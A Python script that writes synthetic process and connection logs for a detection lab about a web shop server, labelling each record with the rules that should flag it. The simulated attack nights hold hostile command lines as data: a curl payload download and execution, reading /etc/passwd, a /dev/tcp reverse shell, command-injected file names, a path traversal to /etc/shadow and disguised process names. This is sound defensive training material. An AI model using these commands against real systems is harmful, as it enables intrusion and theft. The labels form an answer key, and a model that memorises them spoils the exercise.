"""Write the recordings of the lab. Run it again after a change: python3 make-recordings.py

Each record has the labels of the rules that must raise an alarm for it, in "_expect".
The copies for players, in home/recordings, leave the labels out.
"""

import json
import random
from datetime import datetime, timedelta
from pathlib import Path

HERE = Path(__file__).parent
PHP = "/usr/sbin/php-fpm8.2"
NGINX = "/usr/sbin/nginx"
SH = "/bin/sh"
WORDS = ["garden", "teapot", "IMG_4711", "shop-front", "Sencha_2026", "cup-v2", "leaf.01", "box-big"]


class Recording:
    def __init__(self, name: str, start: str, seed: int) -> None:
        self.name = name
        self.time = datetime.fromisoformat(start)
        self.random = random.Random(seed)
        self.records: list[dict] = []
        self.pid = 1000 + seed

    def tick(self, low: int = 5, high: int = 400) -> None:
        self.time += timedelta(seconds=self.random.randint(low, high))

    def start(self, user, program, name, command, parent, ppid=None, expect=(), cwd="/"):
        self.tick()
        self.pid += self.random.randint(1, 40)
        record = {
            "time": self.time.isoformat() + "Z", "event": "start", "pid": self.pid,
            "ppid": ppid if ppid is not None else self.pid - self.random.randint(1, 30),
            "user": user, "program": program, "name": name, "command": command,
            "parent": parent, "cwd": cwd, "_expect": list(expect),
        }
        self.records.append(record)
        return self.pid

    def connect(self, user, program, address, port, pid=None, expect=()):
        self.tick()
        self.records.append({
            "time": self.time.isoformat() + "Z", "event": "connect",
            "pid": pid or self.pid, "user": user, "program": program,
            "address": address, "port": port, "_expect": list(expect),
        })

    # What happens on an ordinary day.
    def kernel_thread(self):
        name = self.random.choice([
            f"[kworker/{self.random.randint(0, 3)}:{self.random.randint(0, 9)}-events]",
            f"[kworker/u8:{self.random.randint(0, 9)}-flush-8:0]",
            f"[kworker/{self.random.randint(0, 3)}:{self.random.randint(0, 3)}H-kblockd]",
            "[jbd2/sda1-8]", f"[ksoftirqd/{self.random.randint(0, 3)}]", "[rcu_preempt]",
            f"[migration/{self.random.randint(0, 3)}]", "[kcompactd0]",
        ])
        self.start("root", "", name, "", "", ppid=2)

    def thumbnail(self, file=None, size=None):
        file = file or f"{self.random.choice(WORDS)}.jpg"
        size = size or self.random.choice(["200x200", "640x480", "1024x768"])
        command = f"/usr/bin/convert /var/www/uploads/{file} -resize {size} /var/www/thumbs/{file}"
        shell = self.start("www-data", SH, "sh", f"{SH} -c {command}", PHP, cwd="/var/www")
        self.start("www-data", "/usr/bin/convert", "convert", command, SH, ppid=shell, cwd="/var/www")

    def php_worker(self):
        self.start("www-data", PHP, "php-fpm8.2", "php-fpm: pool www", PHP)

    def nginx_worker(self, program=NGINX):
        self.start("www-data", program, "nginx", "nginx: worker process", program)

    def daily(self):
        self.start("root", "/usr/local/bin/kworker-stats", "kworker-stats",
                   "/usr/local/bin/kworker-stats --report", "/usr/sbin/cron")
        shell = self.start("backup", SH, "sh", f"{SH} -c /usr/local/bin/shop-backup", "/usr/sbin/cron")
        backup = self.start("backup", "/usr/local/bin/shop-backup", "shop-backup",
                            "/usr/local/bin/shop-backup", SH, ppid=shell)
        ssh = self.start("backup", "/usr/bin/ssh", "ssh", "ssh backup@10.0.0.30 store", "/usr/local/bin/shop-backup", ppid=backup)
        self.connect("backup", "/usr/bin/ssh", "10.0.0.30", 22, pid=ssh)
        self.connect("systemd-timesync", "/usr/lib/systemd/systemd-timesyncd", "10.0.0.1", 123, pid=412)
        apt = self.start("_apt", "/usr/lib/apt/methods/http", "http", "/usr/lib/apt/methods/http", "/usr/bin/apt-get")
        self.connect("_apt", "/usr/lib/apt/methods/http", "10.0.0.40", 80, pid=apt)

    def shop_traffic(self, count):
        for _ in range(count):
            choice = self.random.random()
            if choice < 0.3:
                self.connect("www-data", PHP, "10.0.0.5", 5432)
            elif choice < 0.45:
                self.connect("www-data", PHP, "198.51.100.20", 443)
            elif choice < 0.6:
                self.thumbnail()
            elif choice < 0.85:
                self.kernel_thread()
            elif choice < 0.95:
                self.php_worker()
            else:
                self.nginx_worker()

    def office(self):
        session = self.start("anna", "/bin/bash", "bash", "-bash", "/usr/sbin/sshd", cwd="/home/anna")
        tmux = self.start("anna", "/usr/bin/tmux", "tmux: server", "tmux new -s work", "/bin/bash", ppid=session)
        self.start("anna", "/bin/bash", "bash", "/bin/bash -i", "/usr/bin/tmux", ppid=tmux, cwd="/home/anna")
        self.start("anna", "/usr/bin/journalctl", "journalctl", "journalctl -u nginx --since today", "/bin/bash")
        self.start("anna", "/usr/bin/python3", "python3", "python3 /tmp/sales-report.py", "/bin/bash", cwd="/tmp")

    def deploy(self, number):
        session = self.start("deploy", "/bin/bash", "bash", "bash -c deploy shop-2026.12", "/usr/sbin/sshd")
        tool = self.start("deploy", "/usr/local/bin/deploy", "deploy", "/usr/local/bin/deploy shop-2026.12", "/bin/bash", ppid=session)
        self.start("deploy", f"/var/tmp/deploy-{number}/install", "install",
                   f"/var/tmp/deploy-{number}/install --target /var/www", "/usr/local/bin/deploy", ppid=tool, cwd=f"/var/tmp/deploy-{number}")
        # After an update, the running nginx still uses the replaced program.
        self.nginx_worker(NGINX + " (deleted)")
        self.nginx_worker()

    def write(self, labelled: bool) -> None:
        lines = []
        for number, record in enumerate(self.records, 1):
            record = {"id": f"{self.name}-{number}", **record}
            if not labelled:
                del record["_expect"]
            lines.append(json.dumps(record))
        target = HERE / (f"{self.name}.jsonl" if labelled else f"../home/recordings/{self.name}.jsonl")
        target.write_text("\n".join(lines) + "\n")


def quiet_week() -> Recording:
    week = Recording("quiet-week", "2026-12-01T06:00:00", 1)
    for day in range(7):
        week.time = datetime(2026, 12, 1 + day, 6, 0)
        week.daily()
        week.shop_traffic(35)
        week.office()
        if day in (1, 4):
            week.deploy(20000 + day * 137)
        week.shop_traffic(20)
    return week


def break_in() -> Recording:
    night = Recording("break-in", "2026-12-14T01:30:00", 2)
    night.shop_traffic(25)
    web, temporary, disguised, connection = "web-shell", "temporary-programs", "disguised-process", "unknown-connections"
    night.start("www-data", SH, "sh", f"{SH} -c id", PHP, expect=[web], cwd="/var/www/uploads")
    night.start("www-data", SH, "sh", f"{SH} -c uname -a; cat /etc/passwd", PHP, expect=[web])
    night.thumbnail("cat.jpg", "200x200")
    shell = night.start("www-data", SH, "sh", f"{SH} -c /usr/bin/convert /var/www/uploads/cat.jpg -resize 200x200 "
                        "/var/www/thumbs/cat.jpg; curl -so /tmp/.font-unix/upd http://203.0.113.50/u", PHP, expect=[web])
    curl = night.start("www-data", "/usr/bin/curl", "curl", "curl -so /tmp/.font-unix/upd http://203.0.113.50/u", SH, ppid=shell)
    night.connect("www-data", "/usr/bin/curl", "203.0.113.50", 80, pid=curl, expect=[connection])
    night.shop_traffic(6)
    shell = night.start("www-data", SH, "sh", f"{SH} -c chmod +x /tmp/.font-unix/upd; /tmp/.font-unix/upd", PHP, expect=[web])
    upd = night.start("www-data", "/tmp/.font-unix/upd", "upd", "/tmp/.font-unix/upd", SH, ppid=shell, expect=[temporary])
    worker = night.start("www-data", "/tmp/.font-unix/upd", "[kworker/1:2-events]", "[kworker/1:2-events]",
                         "/tmp/.font-unix/upd", ppid=upd, expect=[temporary, disguised])
    for _ in range(8):
        night.connect("www-data", "/tmp/.font-unix/upd", "203.0.113.50", 443, pid=worker, expect=[connection])
        night.shop_traffic(3)
    night.start("www-data", "/memfd:x (deleted)", "[kthreadd]", "[kthreadd]", "/tmp/.font-unix/upd",
                ppid=worker, expect=[temporary, disguised])
    night.connect("www-data", PHP, "198.51.100.200", 443, expect=[connection])
    night.start("www-data", "/usr/bin/python3", "python3", "python3 -c import pty; pty.spawn('/bin/bash')", PHP, expect=[web])
    night.shop_traffic(15)
    night.daily()
    return night


def another_night() -> Recording:
    """Other tricks, which the rules must also catch."""
    night = Recording("another-night", "2026-12-18T00:10:00", 3)
    web, temporary, disguised, connection = "web-shell", "temporary-programs", "disguised-process", "unknown-connections"
    night.shop_traffic(15)
    night.start("www-data", "/bin/bash", "bash", "/bin/bash -c exec 5<>/dev/tcp/203.0.113.9/53", NGINX, expect=[web])
    night.start("www-data", "/usr/bin/perl", "perl", "perl -e system(@ARGV) id", PHP, expect=[web])
    night.start("www-data", "/bin/dash", "dash", "dash", PHP, expect=[web])
    night.start("www-data", SH, "sh", f"{SH} -c /usr/bin/convert /var/www/uploads/a.jpg -resize 200x200 /var/www/thumbs/$(id).jpg", PHP, expect=[web])
    night.start("www-data", SH, "sh", f"{SH} -c /usr/bin/convert /var/www/uploads/../../../etc/shadow -resize 1x1 /var/www/thumbs/x.jpg", PHP, expect=[web])
    night.start("www-data", SH, "sh", f"{SH} -c /usr/bin/convert /var/www/uploads/a.jpg -resize 200x200 /var/www/thumbs/a.jpg\nid", PHP, expect=[web])
    night.start("www-data", SH, "sh", f"{SH} -c /usr/bin/convert /var/www/uploads/a.jpg -resize 200x200 /var/www/thumbs/a.jpg && id", PHP, expect=[web])
    night.start("www-data", "/var/tmp/deploy-99/install", "install", "/var/tmp/deploy-99/install", PHP, expect=[web, temporary])
    night.start("deploy", "/var/tmp/deploy-77/install", "install", "/var/tmp/deploy-77/install", "/bin/bash", expect=[temporary])
    night.start("deploy", "/var/tmp/deploy-77/../x", "x", "/var/tmp/deploy-77/../x", "/usr/local/bin/deploy", expect=[temporary])
    night.start("deploy", "/var/tmp/deploy-77/install.sh", "install", "/var/tmp/deploy-77/install.sh", "/usr/local/bin/deploy", expect=[temporary])
    night.start("root", "/dev/shm/.s", "s", "/dev/shm/.s", "/bin/bash", expect=[temporary])
    night.start("root", "/tmp/x", "x", "/tmp/x", "/bin/bash", expect=[temporary])
    night.start("root", "/usr/bin/perl", "[ksoftirqd/0]", "[ksoftirqd/0]", "/bin/bash", expect=[disguised])
    night.start("root", "/usr/local/bin/kworker-stats", "[kworker/0:1-events]", "[kworker/0:1-events]", "/bin/bash", expect=[disguised])
    night.start("root", "/dev/shm/.k", "[jbd2/sda1-8]", "[jbd2/sda1-8]", "/bin/bash", expect=[disguised, temporary])
    night.start("root", "/memfd:a (deleted)", "a", "a", "/bin/bash", expect=[temporary])
    night.connect("www-data", "/usr/bin/python3", "10.0.0.5", 5432, expect=[connection])
    night.connect("www-data", "/usr/bin/ssh", "10.0.0.30", 22, expect=[connection])
    night.connect("backup", "/usr/bin/ssh", "10.0.0.31", 22, expect=[connection])
    night.connect("backup", "/usr/bin/ssh", "10.0.0.3", 22, expect=[connection])
    night.connect("www-data", PHP, "198.51.100.20", 8443, expect=[connection])
    night.connect("www-data", PHP, "198.51.100.201", 443, expect=[connection])
    night.connect("www-data", PHP, "10.0.0.50", 5432, expect=[connection])
    night.connect("www-data", PHP + ".bak", "10.0.0.5", 5432, expect=[connection])
    night.connect("root", "/usr/lib/systemd/systemd-timesyncd", "203.0.113.123", 123, expect=[connection])
    night.connect("_apt", "/usr/lib/apt/methods/http", "10.0.0.40", 8080, expect=[connection])
    night.connect("www-data", "/usr/lib/apt/methods/http", "10.0.0.40", 80, expect=[connection])
    night.shop_traffic(15)
    return night


def another_week() -> Recording:
    """Ordinary work in other forms, which must not raise alarms."""
    week = Recording("another-week", "2026-12-20T06:00:00", 4)
    for day in range(3):
        week.time = datetime(2026, 12, 20 + day, 6, 0)
        week.daily()
        week.shop_traffic(40)
        week.office()
        week.deploy(123456 + day)
    for file, size in (("Garden-2026_v2.jpg", "1920x1080"), ("a.jpg", "1x1"), ("photo.JPG", "64x64")):
        week.thumbnail(file, size)
    return week


for make in (quiet_week, break_in, another_night, another_week):
    recording = make()
    recording.write(labelled=True)
    if recording.name in ("quiet-week", "break-in"):
        recording.write(labelled=False)
